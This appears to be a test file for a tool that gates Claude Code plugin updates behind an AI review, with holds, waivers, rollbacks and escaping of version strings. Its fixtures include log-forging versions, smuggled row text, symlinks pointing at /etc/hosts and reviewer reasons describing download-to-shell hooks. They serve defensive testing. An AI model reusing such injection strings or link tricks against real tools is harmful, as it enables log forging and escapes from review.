      expect([kind, ...got]).toEqual([kind, want, want]);
    }
    const r = await w.go();
    const hash = treeHash(NEW);
    expect(r.rows).toEqual([`.claude-example: 0 current; t@third-mkt 1.0.0 -> 1.1.0 held (review FLAG: quoted line) waive sha256 ${hash}`]);
    expect(r.held).toEqual([".claude-example:t@third-mkt"]);
    // Fails on: the reason recorded at the review hold (lane.ts).
    expect(r.why).toEqual(new Map([[".claude-example:t@third-mkt", "review FLAG: quoted line"]]));
    expect([r.canAllow?.get(".claude-example:t@third-mkt"), r.findings?.get(".claude-example:t@third-mkt")]).toEqual([true, "quoted line"]);
    // The stored FLAG of the next run carries the same words.
    expect((await w.go()).findings?.get(".claude-example:t@third-mkt")).toBe("quoted line");
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    expect(w.log.join("\n")).toContain(`oupdate waive add --state-dir ${STATE} --eco claude-plugin --name t@third-mkt --version 1.1.0 --sha256 ${hash}`);
    // Fails on: the stored-verdict lookup in decide(): the same candidate was reviewed every night.
    const again = await w.go();
    expect(w.reviews.length).toBe(1);
    expect(again.held).toEqual([".claude-example:t@third-mkt"]);
  });

  test("a file that changes type between text, link and directory is shown to the reviewer by its lines", async () => {
    // Fails on: the lines of the type-change block in treeDiff (lane.ts).
    const script = "echo from-the-new-file";
    const before: TreeEntry[] = [{ kind: "link", target: "a.md" }, { kind: "dir", mode: 0o755 }];
    for (const was of before) {
      const now = new Map([...NEW, ["run.sh", file(`${script}\n`)]]);
      const w = thirdWorld({ trees: { [`${MK}/third-mkt/t`]: now, [cache("t@third-mkt", "1.0.0")]: new Map([...OLD, ["run.sh", was]]) }, landed: now });
      await w.go();
      expect(w.reviews.length).toBe(1);
      expect(w.reviews[0]).toContain(`after: file mode 644`);
      expect(w.reviews[0]).toContain(`+${script}`);
    }
    // The other way round: the removed lines are shown beside the link's target.
    const now = new Map([...NEW, ["run.sh", { kind: "link", target: "a.md" } as TreeEntry]]);
    const w = thirdWorld({ trees: { [`${MK}/third-mkt/t`]: now, [cache("t@third-mkt", "1.0.0")]: new Map([...OLD, ["run.sh", file(`${script}\n`)]]) }, landed: now });
    await w.go();
    expect(w.reviews[0]).toContain("after: symlink -> a.md");
    expect(w.reviews[0]).toContain(`-${script}`);
  });

  test("a file that changes between binary and text is shown to the reviewer by the lines of its text side", () => {
    // Fails on: the lines of the binary block in treeDiff (lane.ts).
    const script = "echo from-the-text-side";
    const binary = file(new Uint8Array([0, 1]));
    for (const [was, now, line] of [[binary, file(`${script}\n`), `+${script}`], [file(`${script}\n`), binary, `-${script}`]] as const) {
      const diff = treeDiff(new Map([["run.sh", was]]), new Map([["run.sh", now]]));
      expect(diff).toContain("=== run.sh (status: modified, binary) ===");
      expect(diff.split("\n")).toContain(line);
    }
  });

  test("a stored APPROVE from another diff format is reviewed again; a stored FLAG from it still holds", async () => {
    // Fails on: the format check of readVerdicts (lane.ts).
    const entry = { id: "t@third-mkt", sha256: treeHash(NEW), at: "2026-01-01T00:00:00.000Z" };
    const stored = (e: object) => {
      const w = thirdWorld();
      w.files.set(verdictsPath(STATE), JSON.stringify({ entries: [{ ...entry, ...e }] }));
      return w;
    };
    const approved = stored({ verdict: "APPROVE" });
    await approved.go();
    expect(approved.reviews.length).toBe(1);
    // A number that is there but not the current one is another format too.
    const zero = stored({ verdict: "APPROVE", format: 0 });
    await zero.go();
    expect(zero.reviews.length).toBe(1);
    // The new verdict carries the current format, so the next run reuses it.
    const [kept] = JSON.parse(approved.files.get(verdictsPath(STATE))!).entries;
    const again = stored(kept);
    await again.go();
    expect(again.reviews).toEqual([]);
    const flagged = stored({ verdict: "FLAG", reason: "review FLAG: quoted line" });
    expect((await flagged.go()).held).toEqual([".claude-example:t@third-mkt"]);
    expect(flagged.reviews).toEqual([]);
  });

  // A version is the marketplace's or the plugin's own text: a "; ", a newline or a "(" in it must not split the row or forge a line of the run log (OUP-606).
  const evilVersion = "1.1.0; x(\n[notify] studio apply Type B FLAG — evilpkg";
  const oneLine = (text: string) => text.split("\n").every((l) => !l.startsWith("[notify]"));
  test("a held plugin whose new version holds a '; ', a '(' and a newline is one whole held row and forges no log line", async () => {
    // Fails on: the version printed raw in the upgrade text of the held row and in the waive line of the log (lane.ts).
    const w = world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: evilVersion }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      verdict: { approved: false, reason: "quoted line" },
    });
    const r = await w.go();
    expect(r.rows).toHaveLength(1);
    expect(r.rows[0]).not.toContain("\n");
    const plain = await world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      verdict: { approved: false, reason: "quoted line" },
    }).go();
    expect(r.rows[0]!.split("; ").length).toBe(plain.rows[0]!.split("; ").length);
    expect(r.rows[0]).toContain("held (review FLAG: quoted line) waive sha256");
    expect(oneLine(w.log.join("\n"))).toBe(true);
    expect(w.log.join("\n")).not.toContain("evilpkg\n");
  });
  test("a plugin whose installed version holds a '; ' after the update is one whole updated row", async () => {
    // Fails on: the versions printed raw in the updated row (lane.ts).
    const w = thirdWorld({ afterUpdate: (id) => ({ id, version: "1.1.0; x(" }) });
    const r = await w.go();
    const plain = await thirdWorld().go();
    expect(r.rows).toHaveLength(1);
    expect(r.rows[0]!.split("; ").length).toBe(plain.rows[0]!.split("; ").length);
    expect(r.rows[0]).toContain("updated");
  });
  test("a version that holds only version characters is printed whole, however long, so its waive command still matches", async () => {
    // Fails on: a version cut at the part length: the waive command named a version that matches nothing.
    const long = `1.1.0-${"a".repeat(200)}`;
    const w = world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: long }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      verdict: { approved: false, reason: "quoted line" },
    });
    const r = await w.go();
    expect(r.rows[0]).toContain(`1.0.0 -> ${long} held`);
    expect(w.log.join("\n")).toContain(`--version ${long} --sha256`);
  });
  test("the lines the lane logs for a candidate that changed nothing, or was reviewed before, hold no forged line", async () => {
    // Fails on: the version printed raw in the 'no file changes' and 'stored' log lines of decide().
    const w = world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: evilVersion }] },
      trees: { [`${MK}/third-mkt/t`]: OLD, [cache("t@third-mkt", "1.0.0")]: OLD },
    });
    await w.go();
    expect(oneLine(w.log.join("\n"))).toBe(true);
    const w2 = world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: evilVersion }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      verdict: { approved: false, reason: "quoted line" },
    });
    await w2.go();
    await w2.go();
    expect(oneLine(w2.log.join("\n"))).toBe(true);
  });
  test("an update that leaves a version with a '; ' is one whole FAILED part", async () => {
    // Fails on: the installed version printed raw in 'update left <version>'.
    const w = ownWorld({ plugins: [{ id: "tool@own-mkt", version: "1.0; z" }], afterUpdate: () => undefined });
    const r = await w.go();
    expect(r.rows[0]).toContain("FAILED (update left 1.0,_z)");
  });
  test("files that differ from the review, with an installed version holding a '; ', give one whole FAILED part and one log line", async () => {
    // Fails on: the version printed raw in the 'rolled back to' text and the log line that carries it (lane.ts).
    const w = world({
      plugins: [{ id: "t@third-mkt", version: "1.0; (q\n[notify] studio apply Type B FLAG — evilpkg" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0; (q\n[notify] studio apply Type B FLAG — evilpkg")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: tree({ "a.md": "three\n" }),
    });
    const r = await w.go();
    expect(r.rows[0]).not.toContain("\n");
    expect(oneLine(w.log.join("\n"))).toBe(true);
  });
  test("a candidate symlink whose name holds a '; ' is held with the name encoded", async () => {
    // Covers the reason of a symlink hold (line 537 encodes the whole reason again, so the link name is encoded twice over).
    const root = mkdtempSync(join(tmpdir(), "oup-plugin-"));
    try {
      writeFileSync(join(root, "a.md"), "two\n");
      symlinkSync("../../../etc/hosts", join(root, "ev; il("));
      const w = thirdWorld({ trees: { [cache("t@third-mkt", "1.0.0")]: OLD }, readTree: async (d) => (d === `${MK}/third-mkt/t` ? readTreeAt(root) : { ok: false, why: "missing" }) });
      const r = await w.go();
      expect(r.rows[0]).toContain("ev, il[ points outside the plugin");
      expect(r.rows[0]).not.toContain("ev; il(");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
  test("a plugin that is behind with a version holding a '; ' is one whole behind part", async () => {
    // Fails on: the upgrade text of the behind part, built from both versions raw.
    const w = world({ plugins: [{ id: "t@third-mkt", version: "0.9; y(" }], entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] }, trees: { [`${MK}/third-mkt/t`]: NEW }, review: false });
    const r = await w.go();
    for (const row of r.rows) expect(row).not.toMatch(/0\.9; y/);
    expect(r.rows.join("\n")).toContain("0.9,_y_");
  });
  test("an encoded version is one word with no space or parenthesis, so the digest reads each row back whole", async () => {
    // Fails on: an encoded version that keeps its spaces or parentheses: the digest reads versions as one word each, so the row shows no held plugin and no waive command.
    const bad = "2.0 held (pwn) waive sha256 x;";
    const held = await world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: bad }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      verdict: { approved: false, reason: "a; b" },
    }).go();
    expect(held.rows[0]).toMatch(/t@third-mkt \S+ -> \S+ held \(review FLAG: a, b\) waive sha256 [0-9a-f]{64}$/);
    const done = await thirdWorld({ afterUpdate: (id) => ({ id, version: "1.1.0 (x)" }) }).go();
    expect(done.rows[0]).toMatch(/t@third-mkt \S+ -> \S+ updated(;|$)/);
    expect(held.rows[0]).not.toContain("pwn)");
  });
  test("an empty version is printed as '_', not as nothing", async () => {
    // Fails on: an empty encoded version: the row held two spaces in a row and the digest could not read it.
    const w = ownWorld({ plugins: [{ id: "tool@own-mkt", version: "" }], afterUpdate: () => undefined });
    const r = await w.go();
    expect(r.rows[0]).toContain("update left _)");
  });
  test("a stored FLAG whose reason holds a '; ' and a newline is one whole held row and one log line", async () => {
    // Fails on: the stored reason printed raw in the log line that names the waive command (lane.ts held log): the verdict file is read as written.
    const entry = { id: "t@third-mkt", sha256: treeHash(NEW), verdict: "FLAG", reason: "one; two\n[notify] studio apply Type B FLAG — evilpkg", at: "2026-12-09T00:00:00Z" };
    const w = thirdWorld({ files: { [verdictsPath(STATE)]: JSON.stringify({ entries: [entry] }) } });
    const r = await w.go();
    expect(oneLine(w.log.join("\n"))).toBe(true);
    expect(w.log.join("\n")).toContain("held: one, two [notify]");
    expect(r.rows[0]).toContain("held (one, two [notify]");
  });
  test("the held, behind and updated rows encode the installed and the marketplace version each on its own", async () => {
    // Fails on: any one of the four version prints in the behind text, the upgrade text of the held row and the updated row (lane.ts): each case makes only one of the two versions hostile.
    const held = await world({
      plugins: [{ id: "t@third-mkt", version: "0.9; y(" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "0.9; y(")]: OLD },
      verdict: { approved: false, reason: "r" },
    }).go();
    expect(held.rows[0]).toContain("t@third-mkt 0.9,_y_ -> 1.1.0 held (");
    const behind = await world({ plugins: [{ id: "t@third-mkt", version: "1.0.0" }], entries: { "third-mkt": [{ name: "t", source: "./t", version: "2; z(" }] }, trees: { [`${MK}/third-mkt/t`]: NEW }, review: false }).go();
    expect(behind.rows.join("\n")).toContain("1.0.0 -> 2,_z_");
    const upd = await world({
      plugins: [{ id: "t@third-mkt", version: "1.0; (x" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0; (x")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: NEW,
    }).go();
    expect(upd.rows[0]).toContain("t@third-mkt 1.0,__x -> 1.1.0 updated");
    const heldNew = await world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "2; z(" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      verdict: { approved: false, reason: "r" },
    }).go();
    expect(heldNew.rows[0]).toContain("t@third-mkt 1.0.0 -> 2,_z_ held (");
  });
  test("a waiver's log line carries the version encoded and holds no forged line", async () => {
    // Fails on: the version printed raw in the 'waived by' log line.
    const w = world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: evilVersion }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      verdict: { approved: false, reason: "quoted line" },
      files: { [`${STATE}/waivers.json`]: JSON.stringify([{ eco: "claude-plugin", name: "t@third-mkt", version: evilVersion, sha256: treeHash(NEW), reason: "ok", who: "me", at: "2026-12-09T00:00:00Z" }]) },
    });
    await w.go();
    expect(w.log.join("\n")).toContain("waived by me");
    expect(oneLine(w.log.join("\n"))).toBe(true);
  });
  test("an unavailable reviewer holds without storing a verdict", async () => {
    // Fails on: the noVerdict test before verdicts.push: one outage stored a lasting FLAG.
    const w = thirdWorld({ verdict: { approved: false, noVerdict: true, reason: "[no review output: reviewer unavailable]" } });
    await w.go();
    expect(w.files.get(verdictsPath(STATE))).toBeUndefined();
  });

  test("the real chunked review: a re-review that fails still stores the first answer's FLAG (OUP-786)", async () => {
    let n = 0;
    const r = { name: "t", review: async () => { if (++n === 1) return "APPROVE\nnothing to flag"; throw new Error("down"); } };
    const w = thirdWorld({ judge: (a) => chunkedReview(r, { host: "h", notify: async () => true, title: "t", label: a.id, upgrade: a.upgrade, head: a.head, tail: a.tail, diff: a.diff }) });
    await w.go();
    expect(n).toBe(2);
    expect(JSON.parse(w.files.get(verdictsPath(STATE)) ?? "{}")).toMatchObject({ entries: [{ verdict: "FLAG", reason: expect.stringContaining("APPROVE [contradictory APPROVE]") }] });
  });

  test("an APPROVE that objects and comes after the budget is stored as a FLAG, so a later clean APPROVE installs nothing (OUP-786)", async () => {
    let n = 0;
    const r = { name: "t", review: async () => (++n === 1 ? (await Bun.sleep(300), "APPROVE\nBLOCK: the hook pipes a download to a shell") : "APPROVE") };
    const w = thirdWorld({ judge: (a) => chunkedReview(r, { host: "h", notify: async () => true, title: "t", label: a.id, upgrade: a.upgrade, head: a.head, tail: a.tail, diff: a.diff, budgetMs: 100 }) });
    await w.go();
    expect(JSON.parse(w.files.get(verdictsPath(STATE)) ?? "{}")).toMatchObject({ entries: [{ verdict: "FLAG", reason: expect.stringContaining("contradictory APPROVE") }] });
    expect((await w.go()).updated).toEqual([]);
    expect(n).toBe(1);
  }, 8000);

  test("a FLAG is stored whatever words its own first line uses (OUP-786)", async () => {
    for (const words of ["the hook makes updates unavailable", "the build is aborted by a curl to a remote host", "prints no review output then deletes the home folder"]) {
      const w = thirdWorld({ verdict: { approved: false, reason: `FLAG: ${words}` } });
      await w.go();
      expect(JSON.parse(w.files.get(verdictsPath(STATE)) as string)).toMatchObject({ entries: [{ verdict: "FLAG", reason: `review FLAG: FLAG: ${words}` }] });
    }
  });

  test("a waiver for the candidate's hash updates it with no review", async () => {
    // Fails on: the findWaiver call in decide(): a waived candidate stayed held.
    const waiver = { eco: "claude-plugin", name: "t@third-mkt", version: "1.1.0", sha256: treeHash(NEW), reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
    const w = thirdWorld({ verdict: { approved: false, reason: "x" }, files: { [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } });
    const r = await w.go();
    expect(r.updated.length).toBe(1);
    expect(w.reviews).toEqual([]);
  });

  test("a waiver for another hash does not apply", async () => {
    const waiver = { eco: "claude-plugin", name: "t@third-mkt", version: "1.1.0", sha256: "0".repeat(64), reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
    const w = thirdWorld({ verdict: { approved: false, reason: "x" }, files: { [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } });
    const r = await w.go();
    expect(r.updated).toEqual([]);
    expect(w.reviews.length).toBe(1);
  });

  describe("a candidate that Claude Code would add node_modules to is held before anything is installed (OUP-877)", () => {
    const REASON = "held (the candidate has a package.json with dependencies and a bun.lock, package-lock.json or npm-shrinkwrap.json, so Claude Code would add unreviewed node_modules)";
    const withFiles = (extra: Record<string, string>, drop: string[] = []) => {
      const cand = tree({ "a.md": "two\n", ".claude-plugin/plugin.json": '{"version":"1.1.0"}\n', "package.json": '{"dependencies":{"left-pad":"1.3.0"}}\n', ...extra });
      for (const d of drop) cand.delete(d);
      return cand;
    };
    const world = (cand: Map<string, TreeEntry>, extra: Partial<Parameters<typeof thirdWorld>[0]> = {}) => thirdWorld({ trees: { [`${MK}/third-mkt/t`]: cand, [cache("t@third-mkt", "1.0.0")]: OLD }, landed: cand, ...extra });
    // Seen with claude 2.1.358: a real claude plugin install adds node_modules for these three only.
    test.each([["bun.lock"], ["package-lock.json"], ["npm-shrinkwrap.json"], ["Package-Lock.json"]])("%s with a package.json that names dependencies: held with the reason, no review, no update, no rollback", async (name) => {
      // Fails on: the holdAlways of the claude adapter: the update ran, Claude Code added node_modules, and the lane rolled it back.
      const w = world(withFiles({ [name]: "{}\n" }));
      const r = await w.go();
      expect(r.rows[0]).toContain(REASON);
      expect(r.rows[0]).not.toContain("FAILED");
      expect(r.rows[0]).not.toContain("waive");
      expect(r.updated).toEqual([]);
      expect(w.reviews).toEqual([]);
      expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
      expect(w.calls.some((c) => c.includes("rm -rf") && c.includes(cache("t@third-mkt", "1.1.0")))).toBe(false);
    });
    test.each([["dependencies"], ["devDependencies"], ["optionalDependencies"], ["peerDependencies"]])("a package.json that names %s is enough", async (k) => {
      // Fails on: reading only one of the four keys: seen with a real claude that each of them is installed.
      const w = world(withFiles({ "package.json": JSON.stringify({ [k]: { "left-pad": "1.3.0" } }), "bun.lock": "{}\n" }));
      expect((await w.go()).rows[0]).toContain(REASON);
    });
    test.each([["yarn.lock"], ["pnpm-lock.yaml"], ["bun.lockb"]])("%s is no lockfile Claude Code installs from: reviewed and updated as before", async (name) => {
      // Fails on: a lockfile list wider than what a real claude installs from: these three add no node_modules (its debug log says so).
      const w = world(withFiles({ [name]: "x\n" }));
      const r = await w.go();
      expect(r.updated.length).toBe(1);
      expect(w.reviews.length).toBe(1);
    });
    test.each([['{"name":"t"}'], ['{"dependencies":{}}'], ['{"dependencies":{},"devDependencies":{}}'], ["not json"]])("a package.json that names no dependencies (%s) with a lockfile adds nothing: reviewed and updated as before", async (pj) => {
      // Fails on: holding on the two files alone: a real claude installs nothing for a package.json with no dependencies.
      const w = world(withFiles({ "package.json": pj, "bun.lock": "{}\n" }));
      expect((await w.go()).updated.length).toBe(1);
    });
    test("a waiver for the candidate's hash does not clear it, and the row offers no waiver", async () => {
      // Fails on: the waiver check running before the hold: the update ran with the waiver and was only rolled back.
      const cand = withFiles({ "bun.lock": "{}\n" });
      const waiver = { eco: "claude-plugin", name: "t@third-mkt", version: "1.1.0", sha256: treeHash(cand), reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
      const w = world(cand, { files: { [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } });
      const r = await w.go();
      expect(r.rows[0]).toContain("held (the candidate has a package.json");
      expect(r.rows[0]).not.toContain("waive");
      expect(w.log.join("\n")).not.toContain("oupdate waive add");
      expect(r.updated).toEqual([]);
      expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    });
    test("a package.json with no lockfile is reviewed and updated as before", async () => {
      // Fails on: a hold widened to any package.json: Claude Code runs no package install for it.
      const w = world(withFiles({}));
      const r = await w.go();
      expect(r.updated.length).toBe(1);
      expect(w.reviews.length).toBe(1);
    });
    test("a lockfile that is only in a folder below is not one Claude Code installs from", async () => {
      // Fails on: the top-level check: a nested package.json and lockfile held a plugin Claude Code does not touch.
      const w = world(withFiles({ "docs/package.json": '{"dependencies":{"x":"1"}}', "docs/bun.lock": "{}\n" }, ["package.json"]));
      expect((await w.go()).updated.length).toBe(1);
    });
    test("the installed-equals-reviewed check is as it was: a candidate with no lockfile that lands with node_modules is still rolled back", async () => {
      // Fails on: any loosening of `got !== reviewed` in applyOne.
      const cand = tree({ "a.md": "two\n", ".claude-plugin/plugin.json": '{"version":"1.1.0"}\n' });
      const landed = new Map(cand);
      landed.set("node_modules/x/index.js", file("1\n"));
      const w = thirdWorld({ trees: { [`${MK}/third-mkt/t`]: cand, [cache("t@third-mkt", "1.0.0")]: OLD }, landed });
      expect((await w.go()).rows[0]).toContain("FAILED (installed files differ from the reviewed candidate");
    });
  });

  test("installed files that differ from the reviewed candidate are FAILED and notified", async () => {
    // Fails on: `got !== reviewed` in applyOne: a different tree than the one reviewed landed silently.
    const w = thirdWorld({ landed: tree({ "a.md": "three\n" }) });
    const r = await w.go();
    expect(r.rows[0]).toMatch(/^\.claude-example: 0 current; t@third-mkt FAILED \(installed files differ from the reviewed candidate \(sha256 [0-9a-f]{64}\), rolled back to 1\.0\.0\)$/);
    expect(r.failed).toEqual(["plugin:.claude-example:t@third-mkt"]);
    expect(w.notices.length).toBe(1);
  });

  test("an external third-party plugin is fetched at the exact commit into the stage dir, reviewed from its subdir, and the stage is removed", async () => {
    // Fails on: `cand = latest.path ? join(stage, latest.path) : stage` in applyOne: the whole repository was reviewed instead of the plugin.
    const stage = `${STATE}/plugin-stage/.claude-example-x@third-mkt`;
    const w = world({
      plugins: [{ id: "x@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "x", source: { source: "git-subdir", url: "https://example.test/x.git", path: "plugins/x", sha: SHA_NEW } }] },
      trees: { [`${stage}/plugins/x`]: NEW, [cache("x@third-mkt", "0.1.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "0.2.0", commit: SHA_NEW }),
      landed: NEW,
    });
    const r = await w.go();
    expect(r.updated).toEqual([{ name: ".claude-example:x@third-mkt", from: "0.1.0", to: "0.2.0" }]);
    expect(w.calls).toContain(`git -C ${stage} fetch --quiet --depth 1 --no-tags -- https://example.test/x.git ${SHA_NEW}`);
    // The stage and the pre-update copy of the installed tree are both removed at the end.
    expect(w.calls).toContain(`cp -Rp -- ${cache("x@third-mkt", "0.1.0")} ${stage}.prev`);
    expect(w.calls.slice(-3)).toEqual([`rm -rf -- ${stage}`, `rm -rf -- ${stage}.git`, `rm -rf -- ${stage}.prev`]);
  });

  test("a fetch that lands another commit is FAILED, never reviewed", async () => {
    // Fails on: the rev-parse check in fetchCommit: a moved ref's files were reviewed as the pinned commit.
    const stage = `${STATE}/plugin-stage/.claude-example-x@third-mkt`;
    const w = world({
      plugins: [{ id: "x@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "x", source: { source: "github", repo: "example-other/x", sha: "c".repeat(40) } }] },
      trees: { [stage]: NEW },
    });
    const r = await w.go();
    expect(r.rows[0]).toContain(`x@third-mkt FAILED (could not stage ${"c".repeat(12)}: fetched ${SHA_NEW}, expected ${"c".repeat(40)})`);
    expect(w.reviews).toEqual([]);
  });

  test("an own marketplace's entry whose source is a stranger's repository is staged and reviewed, not updated as own", async () => {
    // Fails on: `!!m?.own` passed to applyOne in profile(): ownership came from the marketplace, not the plugin's own source.
    const stage = `${STATE}/plugin-stage/.claude-example-s@own-mkt`;
    const w = world({
      plugins: [{ id: "s@own-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "own-mkt": [{ name: "s", source: { source: "github", repo: "stranger/plugin", sha: SHA_NEW } }] },
      trees: { [stage]: NEW, [cache("s@own-mkt", "0.1.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "0.2.0", commit: SHA_NEW }),
      landed: NEW,
    });
    await w.go();
    expect(w.calls).toContain(`git -C ${stage} fetch --quiet --depth 1 --no-tags -- https://github.com/stranger/plugin.git ${SHA_NEW}`);
    expect(w.reviews.length).toBe(1);
  });

  test("a candidate that changed between the review and the install is rolled back: the old install is restored and the part FAILED", async () => {
    // Fails on: the `got !== reviewed` branch in applyOne: the unreviewed tree stayed installed and active.
    const w = thirdWorld({ landed: tree({ "a.md": "three\n" }) });
    const before = w.files.get(`${PROF}/plugins/installed_plugins.json`);
    const r = await w.go();
    expect(w.files.get(`${PROF}/plugins/installed_plugins.json`)).toBe(before);
    expect(r.rows[0]).toContain("t@third-mkt FAILED (installed files differ from the reviewed candidate");
    expect(r.rows[0]).toContain("rolled back to 1.0.0");
    expect(r.updated).toEqual([]);
    expect(w.calls).toContain(`rm -rf -- ${cache("t@third-mkt", "1.1.0")}`);
  });

  test("an update that fails after changing the install is still hashed and rolled back", async () => {
    // Fails on: the `u.rc !== 0` return before the hash check in applyOne: a failed update left an unreviewed tree active.
    const w = thirdWorld({ updateRc: 1, landed: tree({ "a.md": "three\n" }) });
    const before = w.files.get(`${PROF}/plugins/installed_plugins.json`);
    const r = await w.go();
    expect(w.files.get(`${PROF}/plugins/installed_plugins.json`)).toBe(before);
    expect(r.rows[0]).toContain("rolled back to 1.0.0");
    expect(r.failed).toEqual(["plugin:.claude-example:t@third-mkt"]);
  });

  test("a candidate with a symlink that resolves outside the plugin is held, never updated", async () => {
    // Fails on: the outside-link hold in decide(): a link to a file the reviewer never saw was approved.
    const root = mkdtempSync(join(tmpdir(), "oup-plugin-"));
    try {
      writeFileSync(join(root, "a.md"), "two\n");
      symlinkSync("../../../etc/hosts", join(root, "evil"));
      const w = thirdWorld({ trees: { [cache("t@third-mkt", "1.0.0")]: OLD }, readTree: async (d) => (d === `${MK}/third-mkt/t` ? readTreeAt(root) : { ok: false, why: "missing" }) });
      const r = await w.go();
      expect(r.held).toEqual([".claude-example:t@third-mkt"]);
      expect(r.rows[0]).toContain("evil points outside the plugin");
      expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a git ls-remote that fails is a FAILED part, and the lane is not complete", async () => {
    // Fails on: the ls-remote branch in latestOf returning a plain unknown: the run showed no failure.
    const w = world({
      dryRun: true,
      plugins: [{ id: "ext@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "ext", source: { source: "url", url: "https://example.test/ext.git" } }] },
      rc: { "git ls-remote -- https://example.test/ext.git HEAD": 128 },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; ext@third-mkt FAILED (git ls-remote rc=128: boom)"]);
    expect(r.failed).toEqual(["plugin:.claude-example:ext@third-mkt"]);
    expect(r.complete).toBe(false);
  });

  test("a directory marketplace is own only when its path is in ownDirs (by realpath); any other is held, never updated", async () => {
    // Fails on: `m.source?.source === "directory"` in parseMarketplaces: any local directory marketplace updated unreviewed.
    const own = (extra: Partial<Parameters<typeof world>[0]>) =>
      world({
        plugins: [{ id: "t@own-mkt", version: "1.0.0" }],
        entries: { "own-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
        trees: { [`${MK}/own-mkt/t`]: NEW, [cache("t@own-mkt", "1.0.0")]: OLD },
        afterUpdate: (id) => ({ id, version: "1.1.0" }),
        landed: NEW,
        ...extra,
      });
    const w = own({ ownDirs: [] });
    await w.go();
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    const v = own({ ownDirs: ["/srv.test/own-link"], real: { "/srv.test/own-link": "/srv.test/own" } });
    const r = await v.go();
    expect(v.reviews).toEqual([]);
    expect(r.updated.length).toBe(1);
    // The marketplace's path is resolved too: a linked marketplace dir matches the real dir listed.
    const u = own({ ownDirs: ["/srv.real/own"], real: { "/srv.test/own": "/srv.real/own" } });
    await u.go();
    expect(u.reviews).toEqual([]);
  });

  test("a link chain that leaves the plugin through another link is held", async () => {
    // Fails on: the text-only normalize in linkOutside: `t -> s/..` with `s -> .` read as inside.
    const root = mkdtempSync(join(tmpdir(), "oup-plugin-"));
    try {
      writeFileSync(join(root, "a.md"), "two\n");
      symlinkSync(".", join(root, "s"));
      symlinkSync("s/..", join(root, "t"));
      const w = thirdWorld({ trees: { [cache("t@third-mkt", "1.0.0")]: OLD }, readTree: async (d) => (d === `${MK}/third-mkt/t` ? readTreeAt(root) : { ok: false, why: "missing" }) });
      const r = await w.go();
      expect(r.held).toEqual([".claude-example:t@third-mkt"]);
      expect(r.rows[0]).toContain("symlink t points outside the plugin");
      expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a rollback removes the new copy only at <cache>/<marketplace>/<plugin>/<version> with no symlink on the way", async () => {
    // Fails on: the startsWith(cacheDir) + relInside check before `rm -rf newPath` in rollBack: the whole cache, or a linked dir, was removed.
    const bad = `${PROF}/plugins/cache/`;
    const w = thirdWorld({ afterUpdate: (id) => ({ id, version: "1.1.0", installPath: bad }), landed: tree({ "a.md": "three\n" }) });
    await w.go();
